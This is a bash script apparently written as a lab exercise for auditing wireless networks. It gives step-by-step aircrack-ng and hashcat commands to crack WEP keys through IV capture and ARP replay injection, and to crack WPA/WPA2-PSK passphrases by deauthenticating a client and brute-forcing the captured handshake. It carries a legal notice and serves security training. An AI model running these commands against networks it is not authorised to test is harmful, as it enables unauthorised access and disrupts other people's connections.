#!/usr/bin/env bash
# Experiment 11: Wireless security audit (WEP / WPA-PSK).
#
# REQUIREMENTS
#   - Wireless adapter that supports monitor mode + injection
#     (e.g. Alfa AWUS036NHA, AWUS036ACH).
#   - Kali Linux or any distro with `aircrack-ng` suite.
#
# LEGAL: Run only against networks you own or have written permission
#        to test. Unauthorized cracking is a crime.

set -euo pipefail

IFACE="wlan0"
MON="${IFACE}mon"

# 0. Identify the adapter and put it into monitor mode.
sudo airmon-ng check kill            # kill conflicting services
sudo airmon-ng start "$IFACE"        # creates wlan0mon
iwconfig

# 1. Scan for nearby networks.
sudo airodump-ng "$MON"
# Note BSSID, channel (CH) and ESSID of your TARGET network.

# ===========================================================================
# A. WEP cracking
# ===========================================================================

TARGET_BSSID="AA:BB:CC:DD:EE:FF"
CHAN=6
CAP_PREFIX="wep-cap"

# 2. Capture IVs from the target only.
sudo airodump-ng -c "$CHAN" --bssid "$TARGET_BSSID" -w "$CAP_PREFIX" "$MON"

# 3. (Optional, in another terminal) Inject ARP requests to speed up IV collection.
sudo aireplay-ng -1 0 -a "$TARGET_BSSID" "$MON"        # fake auth
sudo aireplay-ng -3 -b "$TARGET_BSSID" "$MON"          # ARP replay

# 4. Once you have ~40,000+ IVs (DATA column), crack:
aircrack-ng "${CAP_PREFIX}-01.cap"
# Expected: KEY FOUND ! [ AA:BB:CC:DD:EE ]

# ===========================================================================
# B. WPA / WPA2-PSK cracking
# ===========================================================================

TARGET_BSSID="11:22:33:44:55:66"
CHAN=11
CLIENT_MAC="AA:11:22:33:44:55"        # an associated client
WPA_CAP="wpa-cap"

# 5. Start capture targeting the AP.
sudo airodump-ng -c "$CHAN" --bssid "$TARGET_BSSID" -w "$WPA_CAP" "$MON"

# 6. Force a re-handshake by deauthing one client (in a second terminal).
sudo aireplay-ng -0 5 -a "$TARGET_BSSID" -c "$CLIENT_MAC" "$MON"
# Watch the airodump-ng top-right corner for "WPA handshake: <BSSID>".

# 7. Crack offline against a wordlist.
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b "$TARGET_BSSID" "${WPA_CAP}-01.cap"

# Faster: convert to hashcat format and use GPU.
hcxpcapngtool -o wpa.hash "${WPA_CAP}-01.cap"
hashcat -m 22000 wpa.hash /usr/share/wordlists/rockyou.txt

# 8. Cleanup.
sudo airmon-ng stop "$MON"
sudo systemctl restart NetworkManager
